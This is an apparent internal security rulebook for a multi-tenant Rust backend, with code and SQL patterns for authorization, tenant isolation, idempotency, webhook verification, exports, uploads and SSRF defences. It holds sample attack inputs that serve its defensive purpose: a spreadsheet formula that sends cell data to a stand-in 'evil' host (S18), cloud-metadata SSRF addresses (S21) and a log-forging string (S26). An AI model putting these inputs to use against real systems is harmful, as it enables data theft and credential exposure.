# Rules S — Security

Implementation patterns (Actor extractor, permission registry, middleware) live in the
`backend-auth` and `rbac` skills. The review procedure lives in `backend-security-review`.

## S01 — Explicit authorization in every protected handler

```rust
pub(super) async fn create(
    actor: Actor,
    State(svc): State<EventPackageService>,
    ValidatedJson(input): ValidatedJson<EventPackageRequest>,
) -> Result<(StatusCode, Json<EventPackageDto>), AppError> {
    actor.require(Permission::EventPackagesWrite)?;   // first statement
    let package = svc.create(&actor, input).await?;
    Ok((StatusCode::CREATED, Json(package)))
}
```

- Extracting `Actor` returns 401 when no valid token is present.
- `require` returns 403 when the permission is missing (`is_system` bypasses it).
- Every route gates itself. No route relies on a parent router for authorization; sub-routes
  such as `/export`, `/preview`, and `/{id}/status` are the most common misses.
- Map: read/list/export → `*Read`; create/update/actions → `*Write`; delete → `*Delete`.
- Public routes (login, health) do not extract `Actor` and say so in a comment.
- Exception, **authenticated-only**: a self-service handler extracts `Actor`, has no `actor.require`,
  and reads or writes only rows of `actor.user_id()` (S05). Use it for "my profile", "change my
  password", "my sessions". Do not use it when a permission key fits, or when the handler reaches
  another user's row. Say so in a comment on the handler.
- Tests for the exception: 401 without a token; own-row scope (another user's id → 404). There is
  no 403 test, because there is no permission.

## S02 — Audit every mutation

Every service method that creates, updates, deletes, or changes state calls
`audit::record(..)` inside the same transaction as the change. If the change rolls back, the
audit entry rolls back too; if the audit write fails, the change fails. Reads are not audited.
Pattern: `../audit-log.md`.

## S03 — Logs contain no secrets

Never log tokens, passwords, password hashes, `Authorization` headers, or full request bodies.
Log ids and outcomes. `platform::access_log` writes the route pattern, never the path, the query, or a body.

## S04 — Secrets come from the environment

Database URLs, signing keys, and API keys are read in `config.rs` from env vars. They never
appear in code, tests, fixtures, or committed `.env` files. `.env.example` lists the names
with placeholder values.

## S05 — Ownership and scope checks (IDOR)

A permission says "may edit orders". It does not say "may edit this order". When data
belongs to a user, region, or branch, the service checks scope:

```rust
let order = repository::find_by_id(&mut *tx, id).await?.ok_or(OrderError::NotFound(id))?;
if !actor.can_access_outlet(order.outlet_id) {
    return Err(OrderError::NotFound(id)); // 404, not 403: do not confirm the id exists
}
```

## S06 — Request size limits

`app.rs` keeps the global `DefaultBodyLimit` and `RequestBodyLimitLayer` (1 MiB). A route-level
`.layer(DefaultBodyLimit::max(..))` cannot raise it: the global `RequestBodyLimitLayer` wraps
every route and answers 413 first. An upload route gets a larger limit by the pattern of ADR 0013:
it is merged after the global body-limit layers with its own limit layers (`app.rs`). Upload routes validate MIME type and size before parsing,
and never derive storage keys from the user's filename (use `Uuid::now_v7()` + a fixed extension).
S19 adds the type check by magic bytes and private storage.

## S07 — CORS

`CorsLayer` lists exact origins from config. `allow_origin(Any)` together with credentials is
forbidden. Same-origin deployments (the web BFF calls the API server to server) need no CORS at all.

## S08 — Supply chain

`cargo deny check` runs in the quality gate. A new advisory blocks the merge until the crate
is updated or the advisory is explicitly ignored in `deny.toml` with a reason and a date.

## Fraud and integrity (S09–S19)

Aksara holds money, quota, and participant data for many Tenants. An operator, a customer, or
another Tenant can try to read or change them. Each rule below closes one class of fraud.
Every module README lists its own abuse cases; T11 turns each one into a test.

Status of the examples:
- `actor.tenant_id()` does not exist yet. It arrives with the Lembaga scope of the Portal session
  (ADR 0015). **[Likely]** name and signature.
- The codes `invalid_state`, `stale_version`, `idempotency_key_reused`, and
  `idempotency_in_progress` are `AppError` variants (`errors.md`).
- Crates not yet in `[workspace.dependencies]` (`sha2`, `hmac`, `hex`) need G15. **[Likely]**
  versions: `hmac` 0.13 with `sha2` 0.11 (both on `digest` 0.11).

## S09 — Tenant isolation

**Why.** Staff of Tenant B changes `/invoices/<id>` to an id of Tenant A and reads a client's
bill and a participant's answers. Or a service forgets one check and attaches a participant of
Tenant B to an invoice of Tenant A.

**Pattern.** The database refuses cross-Tenant references. The repository filters every
query by the actor's Tenant.

```sql
-- Parent: the (tenant_id, id) pair is the target of composite FKs.
CREATE TABLE clients (
    id         UUID PRIMARY KEY,
    tenant_id  UUID NOT NULL REFERENCES tenants (id),
    name       TEXT NOT NULL,
    created_at TIMESTAMPTZ NOT NULL DEFAULT now(),
    updated_at TIMESTAMPTZ NOT NULL DEFAULT now(),
    UNIQUE (tenant_id, id)
);

CREATE TABLE invoices (
    id         UUID PRIMARY KEY,
    tenant_id  UUID NOT NULL REFERENCES tenants (id),
    customer_id  UUID NOT NULL,
    number     TEXT NOT NULL,
    created_at TIMESTAMPTZ NOT NULL DEFAULT now(),
    updated_at TIMESTAMPTZ NOT NULL DEFAULT now(),
    UNIQUE (tenant_id, id),
    UNIQUE (tenant_id, number),
    -- A client of another Tenant cannot be attached, even when the service forgets to check.
    FOREIGN KEY (tenant_id, customer_id) REFERENCES clients (tenant_id, id)
);
CREATE INDEX invoices_tenant_customer_idx ON invoices (tenant_id, customer_id);
```

```rust
// repository.rs: tenant_id is the first parameter of every function on a Tenant-owned table.
pub(super) async fn find_by_id(
    db: impl PgExecutor<'_>,
    tenant_id: Uuid,
    id: Uuid,
) -> sqlx::Result<Option<Invoice>> {
    sqlx::query_as!(
        Invoice,
        r#"SELECT id, tenant_id, customer_id, number, created_at, updated_at
           FROM invoices
           WHERE tenant_id = $1 AND id = $2"#,
        tenant_id,
        id,
    )
    .fetch_optional(db)
    .await
}

// service.rs: the Tenant comes from the actor, never from the request.
let invoice = repository::find_by_id(&self.db, actor.tenant_id(), id)
    .await?
    .ok_or(InvoiceError::NotFound(id))?; // 404 for another Tenant's id too
```

**Test.** A two-Tenant fixture: an actor of Tenant B gets `NotFound` on Tenant A's record for
detail, update, and delete, and an empty list (T10).

## S10 — Server-computed authority and money fields

**Why.** A client-side form sends `"unit_price": 1000` for a vaccine that costs 250,000, or
`"discount": 250000`, or `"status": "paid"`. A server that stores what it receives sells
the vaccine at the client's price.

**Pattern.** The request carries ids, quantities, and user text. The service loads prices and
rules from the database and computes the rest.

```rust
#[derive(Debug, Deserialize, Validate, ToSchema)]
#[serde(deny_unknown_fields)] // an extra "unit_price" or "total" is a 400, not ignored
pub struct InvoiceLineRequest {
    pub package_id: Uuid,
    #[validate(range(min = 1, max = 10_000))]
    pub quantity: i64,
}
```

The service reads `unit_price` from `event_packages` (scoped by Tenant, S09), computes line totals
and the invoice total (S12), and sets `status`, `created_by = actor.user_id()`, and the
timestamps itself.

**Test.** A request with an extra `unit_price` or `status` field returns 400. A request with a
valid body stores the database price, not a client value.

## S11 — Idempotency keys for money, quota, and side effects

### S11 exceptions

A route may skip the header only when the user approves an S11 exception row in the module
README SOP table. The row names the route, the approval date, and the guard that gives the S11
outcome. Three guard kinds are approved:

| Guard | Routes | Why no header | Required tests |
|---|---|---|---|
| Server-side dedupe row | Public mail routes (register, resend, forgot) | A public caller has no actor for the `idempotency_keys` scope | A replay inside the dedupe window sends no second mail; parallel calls send one |
| State guard | Reset, change password, refresh | The state change cannot repeat: a used link, an old password, or a revoked session fails the replay | A replay gets the guard's error and sends nothing; parallel calls give one change and one mail |
| Threshold with a throttle row | The `login_blocked` notice on login | The mail goes out only when the threshold is first crossed; the throttle row stops every later crossing | A second or parallel crossing in the window sends nothing |

The "Required tests" of a row hold for every route the row lists: a sequential replay and ten
parallel calls per route, not one route standing for the others.

Each exception still uses the outbox (J02) for its mail. Worker retries dedupe at the provider
(for example `Resend-Idempotency-Key` = job id). A money, quota, or financial-document route
never gets an exception.


**Why.** The network drops the response of "record payment". The browser retries, or the
operator clicks twice. Without a key, the customer pays once and the Tenant records two
payments, or a refund is paid out twice.

**Pattern.** `platform::idempotency` and the `IdempotencyKey` extractor implement it. The
handler takes `IdempotencyKey(key): IdempotencyKey` (missing or not a UUID → 400). The service
claims the key and does the effect in one transaction. External calls go through the outbox
(J02), so the effect inside the transaction is the outbox row.

Table `idempotency_keys` (migration `20261230100002`): key, request hash, status, stored
response. Hard delete: the `retention.idempotency_keys` schedule deletes rows older than 24 h.
The primary key is `(actor_id, key)`. The Portal work adds `tenant_id` before its first S11 endpoint.
Read the key once before `BEGIN` and count a send window only for a new key, so a blocked request writes
no row.

```rust
// payments/error.rs — the variants the S11 flow needs, on top of the module's own.
#[derive(Debug, thiserror::Error)]
pub enum PaymentError {
    #[error("idempotency key reused with a different request")]
    IdempotencyKeyReused,
    #[error("a request with this idempotency key is still running")]
    IdempotencyInProgress,
    /// `request_hash`, or the stored response does not (de)serialize.
    #[error(transparent)]
    StoredResponse(#[from] serde_json::Error),
    #[error(transparent)]
    Db(#[from] sqlx::Error),
}

impl From<PaymentError> for AppError {
    fn from(err: PaymentError) -> Self {
        match err {
            PaymentError::IdempotencyKeyReused => AppError::IdempotencyKeyReused, // 422
            PaymentError::IdempotencyInProgress => AppError::IdempotencyInProgress, // 409
            PaymentError::StoredResponse(inner) => AppError::Internal(inner.into()), // 500
            PaymentError::Db(inner) => db::app_error(inner), // 503 pool, 504 statement timeout, else 500
        }
    }
}
```

```rust
// payments/service.rs
use platform::idempotency::{self, Claim, Scope};

pub async fn record(&self, actor: &Actor, key: Uuid, input: PaymentRequest) -> Result<PaymentDto, PaymentError> {
    let scope = Scope { actor_id: actor.user_id(), key }; // + tenant_id after the Tenant work
    // The operation name is the audit action, so a key cannot replay another operation.
    let hash = idempotency::request_hash("payments.record", &input)?;
    let mut tx = self.db.begin().await?;

    match idempotency::claim(&mut tx, &scope, &hash).await? {
        Claim::New => {}
        Claim::Replay { body, .. } => return Ok(serde_json::from_value(body)?), // no writes
        Claim::Reused => return Err(PaymentError::IdempotencyKeyReused),
        Claim::InProgress => return Err(PaymentError::IdempotencyInProgress),
    }

    let payment = self.insert_payment(&mut tx, actor, &input).await?; // effect + audit (S02)
    let dto = PaymentDto::from(payment);
    idempotency::complete(&mut tx, &scope, 201, &serde_json::to_value(&dto)?).await?;
    tx.commit().await?;
    Ok(dto)
}
```

- `claim` and `complete` take a `PgTransaction`, so the claim cannot commit apart from the
  effect.
- `request_hash` is SHA-256 of the operation name, a zero byte, and the request JSON. The same
  key and body on another operation is `Reused` (422), never a replay of the other response.
- A second request with the same key waits on the row lock. When the first commits, it gets
  `Replay` with the stored status and body. After 1 s (`lock_timeout`), it gets `InProgress`.
  The wait is short because each waiter holds a pool connection. `claim` restores the
  session's `lock_timeout` afterwards, so the effect's own row locks (D14) can still wait.
- A failed request rolls back, the key row with it. The client can retry with the same key.
- The key is scoped to the actor. One actor cannot replay another actor's key.
- The response DTO derives `Deserialize` too, so a replay returns the same body.
- `complete` fails with `RowNotFound` when the transaction holds no open (`in_progress`)
  claim for the key. A completed key is final; its stored response is never overwritten.
- Every `?` in the service lands in one of the `PaymentError` variants above: `sqlx::Error`
  in `Db`, `serde_json::Error` in `StoredResponse` (500).

**Test.** T08: same key twice → equal response, one payment row, one audit row; same key and a
different body → `IdempotencyKeyReused`; same key and body on another operation →
`IdempotencyKeyReused`; 10 parallel calls with one key → one payment row. Shape:
`apps/core-api/tests/it/idempotency.rs`.

## S12 — Money and quantity invariants

**Why.** An operator enters quantity `-5` on a line, so the invoice total goes down and the
cash drawer is short. A crafted quantity of `i64::MAX / 2` overflows the total to a small
or negative number. A refund larger than the payment sends Tenant money to the customer.

**Pattern.** Constraints in the table and checked arithmetic in the service.

```sql
CREATE TABLE invoice_lines (
    -- ...
    quantity   BIGINT NOT NULL CHECK (quantity > 0),
    unit_price BIGINT NOT NULL CHECK (unit_price >= 0),
    line_total BIGINT NOT NULL CHECK (line_total >= 0)
);

CREATE TABLE payments (
    -- ...
    amount   BIGINT NOT NULL CHECK (amount > 0),
    refunded BIGINT NOT NULL DEFAULT 0 CHECK (refunded >= 0 AND refunded <= amount)
);
```

```rust
#[derive(Debug, thiserror::Error)]
pub enum InvoiceError {
    #[error("the amount is too large")]
    AmountOverflow,
    #[error("the discount is larger than the subtotal")]
    DiscountExceedsSubtotal,
    // ...
}

fn line_total(unit_price: i64, quantity: i64) -> Result<i64, InvoiceError> {
    unit_price.checked_mul(quantity).ok_or(InvoiceError::AmountOverflow)
}

fn total(lines: &[i64], discount: i64) -> Result<i64, InvoiceError> {
    let subtotal = lines
        .iter()
        .try_fold(0_i64, |acc, line| acc.checked_add(*line))
        .ok_or(InvoiceError::AmountOverflow)?;
    if discount > subtotal {
        return Err(InvoiceError::DiscountExceedsSubtotal);
    }
    subtotal.checked_sub(discount).ok_or(InvoiceError::AmountOverflow)
}
```

- Both variants map to `AppError::BadRequest` (400) until a 422 business variant exists.
- A refund increments `refunded` in one statement:
  `UPDATE payments SET refunded = refunded + $3 ... WHERE tenant_id = $1 AND id = $2 AND refunded + $3 <= amount`.
  0 rows → refund exceeds paid (D12). The `CHECK` catches a missed case.
- Never use `wrapping_*`, `saturating_*`, or `as` on money (G04).
- The Tenant stores its currency once. Money columns carry no per-row currency.

**Test.** Unit tests for `line_total` and `total` with `i64::MAX`. Service tests: quantity 0 →
validation error; refund above paid → error and `refunded` unchanged; a direct SQL insert
that breaks a `CHECK` fails (D13).

## S13 — Posted records are immutable

**Why.** After the day closes, a staff member edits a paid invoice from 500,000 down to
300,000 and keeps the difference. Or a quota movement is deleted to hide a missing vial of a
controlled drug. Or a client sends `posted_at` from last month to move income into a closed
period.

**Pattern.** No UPDATE or DELETE path for posted rows. A correction is a new reversal row
that references the original. The database role cannot change posted rows either.

```sql
CREATE TABLE quota_movements (
    id          UUID PRIMARY KEY,
    tenant_id   UUID NOT NULL REFERENCES tenants (id),
    package_id  UUID NOT NULL,
    quantity    BIGINT NOT NULL CHECK (quantity <> 0),
    reverses_id UUID,
    reason      TEXT,
    created_by  UUID NOT NULL,
    posted_at   TIMESTAMPTZ NOT NULL DEFAULT now(),  -- set by the database, never by the request
    created_at  TIMESTAMPTZ NOT NULL DEFAULT now(),
    updated_at  TIMESTAMPTZ NOT NULL DEFAULT now(),
    UNIQUE (tenant_id, id),
    UNIQUE (reverses_id),                            -- one reversal per movement
    CHECK (reverses_id IS NULL OR reason IS NOT NULL),
    FOREIGN KEY (tenant_id, package_id)  REFERENCES event_packages (tenant_id, id),
    FOREIGN KEY (tenant_id, reverses_id) REFERENCES quota_movements (tenant_id, id)
);
-- Delete strategy: never (D11). [Likely] role name; the API must not connect as the table owner.
REVOKE UPDATE, DELETE, TRUNCATE ON quota_movements FROM aksara_app;
```

```rust
pub async fn reverse(&self, actor: &Actor, id: Uuid, reason: &str) -> Result<MovementDto, QuotaError> {
    let mut tx = self.db.begin().await?;
    let original = repository::find_for_update(&mut *tx, actor.tenant_id(), id)
        .await?
        .ok_or(QuotaError::NotFound(id))?;
    let quantity = original.quantity.checked_neg().ok_or(QuotaError::AmountOverflow)?;

    let reversal = repository::insert(&mut *tx, NewMovement {
        tenant_id: original.tenant_id,
        package_id: original.package_id,
        quantity,
        reverses_id: Some(original.id),
        reason: Some(reason),
        created_by: actor.user_id(),
    })
    .await
    .map_err(|err| if is_unique_violation(&err) { QuotaError::AlreadyReversed(id) } else { err.into() })?;

    audit::record(&mut *tx, AuditEntry::new(actor, "quota.reverse", reversal.id)).await?;
    tx.commit().await?;
    Ok(reversal.into())
}
```

A closed period: the insert locks the Tenant's open period row (D14) and fails with
`PeriodClosed` when the period has `closed_at`. Reports read movements by `posted_at`.

**Test.** No `update`/`delete` function exists for posted tables (review). Service tests:
reversal creates a negative row and the balance returns to its old value; a second reversal
→ `AlreadyReversed`; an entry in a closed period → `PeriodClosed`; a body with `posted_at`
→ 400 (S10).

## S14 — Separation of duties

**Why.** An operator gives a friend a 100% discount, or voids a paid invoice and pockets
the cash. A staff member with "manage roles" grants themselves "approve refunds" and then
approves their own refund.

**Pattern.** Each sensitive action has its own permission (for example
`invoices:discount_override`, `payments:refund`, `invoices:void`, `quota:adjust`,
`prices:write`, `roles:write`) and a required `reason`. The service blocks self-approval and
privilege escalation. The audit entry holds before and after values.

```rust
if request.requested_by == actor.user_id() {
    return Err(RefundError::SelfApproval); // 403
}
let after = repository::approve(&mut *tx, actor.tenant_id(), request.id, actor.user_id()).await?;
audit::record(
    &mut *tx,
    AuditEntry::new(actor, "refunds.approve", request.id).with_payload(serde_json::json!({
        "before": { "status": request.status },
        "after": { "status": after.status },
        "reason": input.reason,
    })),
)
.await?;
```

```sql
ALTER TABLE refund_requests
    ADD CONSTRAINT refund_requests_no_self_approval_ck CHECK (approved_by IS NULL OR approved_by <> requested_by);
```

- A discount above the Tenant limit (a Tenant setting) needs the override permission. The
  limit comes from the database, never from the request (S10).
- Role changes: every permission in the grant must be one the actor holds. Otherwise 403.

**Test.** Requester approves own request → `SelfApproval`. Actor without the override
permission and a discount over the limit → 403. Grant of a permission the actor lacks → 403.
The audit payload has `before`, `after`, and `reason`.

## S15 — Rate limits and lockout

**Why.** An attacker guesses OTPs or passwords for a Tenant owner. Or a script calls "send
reminder" thousands of times and the Tenant pays for the messages. Different responses for
"unknown account" and "wrong password" tell the attacker which accounts exist.

**Pattern.** Count attempts per account and per client IP in a fixed window. Return 429 above
the limit. Lock the account after repeated failures and notify its owner.

An endpoint that hides whether an account exists counts in its own window, the same for every
attempt. Never share a window that another flow fills for known accounts only.

```rust
/// Rate-limit key for the client address. IPv6 clients control a whole /64, so count the /64.
fn ip_bucket(ip: IpAddr) -> String {
    match ip {
        IpAddr::V4(v4) => v4.to_string(),
        IpAddr::V6(v6) => {
            let s = v6.segments();
            format!("{:x}:{:x}:{:x}:{:x}::/64", s[0], s[1], s[2], s[3])
        }
    }
}
```

- Read the client IP from `X-Forwarded-For` only when the request comes from the configured
  proxy. Otherwise a client sets any IP it likes.
- Store counters outside the queue Redis (J08). **[Likely]** a separate cache Redis or a
  Postgres table; the choice comes with the auth design.
- Login, OTP, and password reset give the same message and status for unknown accounts and
  wrong secrets.

**Test.** N + 1 attempts → the last one is 429. Two IPv6 addresses in one /64 share a bucket.
Unknown account and wrong password give equal bodies.

## S16 — Verified external callbacks

**Why.** An attacker posts a fake "payment succeeded" webhook, or replays a real one to mark a
second invoice as paid. A client edits the payment-gateway return URL to
`?status=success` and leaves without paying.

**Pattern.** The webhook route is public (no `Actor`, S01 comment). It takes the raw body as
`axum::body::Bytes`, because the signature covers the exact bytes. It parses JSON only after
the check. This is the only exception to H02.

```rust
use hmac::{Hmac, KeyInit, Mac};
use sha2::Sha256;

type HmacSha256 = Hmac<Sha256>;

/// [Likely] signed payload format; follow the provider's documentation.
fn verify_signature(secret: &[u8], timestamp: &str, body: &[u8], signature_hex: &str) -> Result<(), WebhookError> {
    let tag = hex::decode(signature_hex).map_err(|_| WebhookError::BadSignature)?;
    let mut mac = HmacSha256::new_from_slice(secret).map_err(|_| WebhookError::BadSignature)?;
    mac.update(timestamp.as_bytes());
    mac.update(b".");
    mac.update(body);
    // verify_slice compares in constant time. Never compare signatures with `==`.
    mac.verify_slice(&tag).map_err(|_| WebhookError::BadSignature)
}

fn check_timestamp(timestamp: i64, now: i64) -> Result<(), WebhookError> {
    // abs_diff cannot overflow, even for a crafted timestamp.
    if now.abs_diff(timestamp) > 300 {
        return Err(WebhookError::Expired); // older or newer than 5 min
    }
    Ok(())
}
```

```sql
CREATE TABLE payment_webhook_events (
    provider    TEXT NOT NULL,
    event_id    TEXT NOT NULL,
    received_at TIMESTAMPTZ NOT NULL DEFAULT now(),
    PRIMARY KEY (provider, event_id)
);
```

Flow, in one transaction:
1. `INSERT INTO payment_webhook_events ... ON CONFLICT DO NOTHING RETURNING event_id`.
   No row → replay → return 200 and do nothing.
2. Insert an outbox job `payments.confirm` with the payment id (J02).
3. Commit and return 200.

The `payments.confirm` job reads the payment from the provider API (C04 timeout, outside any
transaction, D03). It marks the payment paid only if the provider amount equals the expected
amount, with a conditional update `... AND status = 'pending'` (D12). The browser return page
only shows the current status.

`hmac::Mac::verify_slice` is constant-time: it uses `subtle::ConstantTimeEq`
(`digest` 0.11 `mac.rs`, checked in the local crate source).

**Test.** Bad signature → 401 and no row. Old timestamp → 401. Same event twice → 200 both
times, one event row, one outbox row. Job test with a fake provider (external IO): amount
mismatch → the payment stays `pending`.

## S17 — Append-only audit log

**Why.** A staff member who voided an invoice deletes the audit row, so nobody can see who
did it. Audit only proves anything if the application cannot change it.

**Pattern.** The migration that creates `audit_logs` sets the grants.

```sql
-- [Likely] role name. The API connects as a role that does not own the table.
REVOKE UPDATE, DELETE, TRUNCATE ON audit_logs FROM aksara_app;
GRANT INSERT, SELECT ON audit_logs TO aksara_app;
```

- Grants do not apply to a superuser or the table owner. Staging and production connect as a
  separate role. Local setup may use the owner; the review checks the migration.
- Redact before you call `with_payload`: no passwords, tokens, full card or bank numbers, or
  exam answers the audit reader does not need (S03).
- Retention: the function `purge_audit_logs()` runs as the owner and deletes rows older than 2 years only.

**Test.** `crates/platform/src/audit.rs` → `grant_tests` checks the grants of `aksara_app`. Review the
migration as well.

## S18 — Exports

**Why.** A staff member exports the full participant list with phone numbers before leaving for a
competitor. Or a client name `=HYPERLINK("http://evil/?"&A1,"Klik")` runs as a formula when
the OWNER opens the CSV in a spreadsheet.

**Pattern.** A dedicated permission (`<module>:export`), a row cap for synchronous exports, a
background job above the cap (J10), an audit entry with the filter used, and cell escaping.

```rust
// `escape_cell` and its partner `unescape_cell`: import-pipeline/references/csv.md §5. A text that starts with a sign,
// also after `'`, gets one more `'`; an import takes exactly that one off.
```

Write numbers as number cells, not text, so a negative amount is not escaped.

**Test.** `escape_cell` unit test for each start character. Export without the permission →
403. An export writes one audit row. A request above the cap → 202 with a job, not a huge
response.

## S19 — Uploads

**Why.** A user uploads an HTML file named `xray.png` with `Content-Type: image/png`. The
server serves it inline from the app domain, and the script in it steals the session of the
operator who opens it.

**Pattern.** Size limit per route (S06). Detect the type from the first bytes. Store under a
random name in private storage. Download through a short-lived signed URL with
`Content-Disposition: attachment`, `X-Content-Type-Options: nosniff`, and the stored type.

```rust
#[derive(Debug, Clone, Copy)]
enum UploadKind { Png, Jpeg, Pdf }

/// Type from magic bytes. The client `Content-Type` and file name are ignored.
fn sniff(bytes: &[u8]) -> Option<UploadKind> {
    match bytes {
        [0x89, b'P', b'N', b'G', ..] => Some(UploadKind::Png),
        [0xFF, 0xD8, 0xFF, ..] => Some(UploadKind::Jpeg),
        [b'%', b'P', b'D', b'F', ..] => Some(UploadKind::Pdf),
        _ => None,
    }
}

let storage_key = format!("{}/{}.{}", actor.tenant_id(), Uuid::now_v7(), kind.extension());
```

**[Likely]** the storage backend and URL signing come with the first upload module.

**Test.** HTML bytes with a `.png` name → 422 or 400. A file over the route limit → 413. The
stored key never contains the user's file name.

## S20 — One identity per route group

**Why.** An Internal Admin token that works on a Portal route, or the reverse, merges two
identity domains (`docs/product-context.md` → Identity boundaries). A route that trusts a
`role` field in the body lets a Portal account call admin functions (OWASP API5).

**Pattern.** Each route group extracts its own actor type, bound to one token audience.
`/admin/*` takes an `Account` actor, `/portal/*` a `PortalAccount` actor, `/v1/*` an API client. The
extractor rejects a token with another audience with 401. **[Likely]** the extractor names come
with the authentication design.

**Test.** A Portal token on one `/admin/*` route → 401. An Account token on one `/portal/*` route
→ 401. Run both for every new route group.

## S21 — No server-side request to a user-supplied URL (SSRF)

**Why.** A Tenant sets a "webhook URL" or "logo URL" to `http://169.254.169.254/` or an internal
host. The API fetches it and leaks cloud credentials or internal data (OWASP API7).

**Pattern.** Allow only `https` and a host allowlist. Resolve the host, then reject private,
loopback, link-local, and metadata ranges on the resolved address. Disable redirects, or check
each hop again. Set a timeout (C04) and a response size cap.

**Test.** `http://127.0.0.1`, `http://169.254.169.254`, a host that resolves to `10.0.0.1`, and a
redirect to an internal host are each rejected.

## S22 — Bounded cost per request (resource consumption)

**Why.** One slow query, one huge array in a body, or one unindexed `ILIKE '%x%'` on a large
table takes all pool connections. Then every Tenant waits (OWASP API4).

**Pattern.**
- `platform::db` owns the limits. `pool_options` sets `acquire_timeout` (`ACQUIRE_TIMEOUT`, 5 s).
  `runtime_options` sets the role `aksara_app` and sends `statement_timeout` (`STATEMENT_TIMEOUT`, 10 s) and
  `idle_in_transaction_session_timeout` (15 s) as startup parameters on every connection, so
  they hold for every role and every database, local and deployed. The API and the worker use
  both; `migrate` does not, because a migration may run longer than a request.
- A job that needs longer sets `SET LOCAL statement_timeout = '…'` inside its transaction.
- A module error maps its `Db` arm with `db::app_error`: a full or closed pool → 503
  `service_unavailable`, a cancelled statement → 504 `timeout`, anything else → 500.
- The 30 s request timeout in `app.rs` stays on (`REQUEST_TIMEOUT`, 504 `timeout`). Page size
  stays ≤ 100 (D10, `platform::pagination`).
- Request DTOs cap array lengths and string lengths with `#[validate(length(max = N))]`.
- Free-text search uses an index that supports it (`pg_trgm`), or a prefix match. A `pg_trgm`
  search requires a term with at least 3 letters or digits in a row (D02).

**Test.** A body with an array over the cap → 422 `validation_failed` (`ValidatedJson`). A body
over the global limit → 413. A list with `limit=1000` returns at most 100. The pool and session
limits are tested in `platform::db::tests` (`SHOW statement_timeout`, `pg_sleep` past the limit →
504, `PoolTimedOut` → 503).

## S23 — Third-party responses are untrusted

**Why.** A payment, messaging, or lab API returns an unexpected shape, a huge body, or a forged
status. Trusting it marks an invoice paid or overwrites participant data (OWASP API10).

**Pattern.** Deserialize into a typed struct and validate it. Cap the body size and set a
timeout (C04). Re-check any money or status claim against our own record or a second provider
read (S16).

## S24 — Known deployed surface

**Why.** A debug route, an unauthenticated Swagger UI, or the apalis board in production hands
an attacker a map or a control panel (OWASP API9).

**Pattern.** The router serves no documentation or debug route in production. If one is needed,
it sits behind authentication and a permission. Every route appears in `openapi.json` (H07).

**Test.** A router test lists the routes and fails on any route that is not in `openapi.json`
and not on an explicit allowlist (`/health`, `/health/ready`).

## S25 — Credential storage

**Why.** A leaked table of plain or fast-hashed passwords or API keys gives the attacker every
account. A session that survives a password change keeps a thief logged in (OWASP API2).

**Pattern.** Hash passwords with `argon2id` inside `spawn_blocking` (C01). Store API keys and
refresh tokens as a hash and compare in constant time. Keep sessions revocable on the server. A
password or key change revokes the other sessions. **[Likely]** the session store comes with the
authentication design.

## S26 — No injection into logs, headers, or redirects

**Why.** A name with a newline forges a log line. A CR/LF in a header value splits the response.
A user-controlled redirect sends a Tenant user to a phishing page.

**Pattern.** Log user values as `tracing` fields with the Debug form (`name = ?value`), which
escapes CR, LF, and quotes. `%value` (Display) writes a newline as is in the text formatter.
Production logs use `LOG_FORMAT=json`, which escapes control characters in every field. Never
put a user value in the message string. Reject CR and LF in any value written to a header.
Redirect only to a fixed path or an allowlisted origin (the BFF uses `safeRedirect`, FS04).

**Test.** A name `"Alice\nINFO forged"` produces one log line in both formats. A header value
with CR or LF is rejected.

## S27 — One key, one task

**Why.** When a form needs a read key of another module, people give that key, and the user sees far more than
the form needs. The full pattern is in the `rbac` skill.

- The options endpoint calls `require_reference(&actor, Reference::X)?` first.
- It answers active rows in the scope of the caller, at most 20, with `id`, `label`, and `hint`.
- The save loads the chosen id again: missing or out of scope is 404, inactive is 409 `inactive`.
- Test with an actor that holds only the key of the task: the task works, the page of the other module is 403.

## S28 — Audit rows without personal data

An audit row outlives the record: 2 years against 1 year for the data of an event. A name in the payload would survive
the deletion that we promise (`docs/product-context.md`). For a participant, store `{"changed": ["name", "email"]}`, never the values.
An internal Account keeps before and after values: it is staff data, and S14 needs them. `purge_audit_logs()` deletes old rows; the
runtime role has no other way.

## Other checks for the security review

- Background jobs re-validate their payload when they start; never trust enqueue-time data.
- Job payloads carry no secrets or tokens (J04).
- The apalis board, if enabled, is behind authentication and a `jobs:admin` permission.
- Redis or cache keys use validated ids, never raw user input.
- Password hashing and credential storage: S25. Rate limits for credential endpoints: S15.
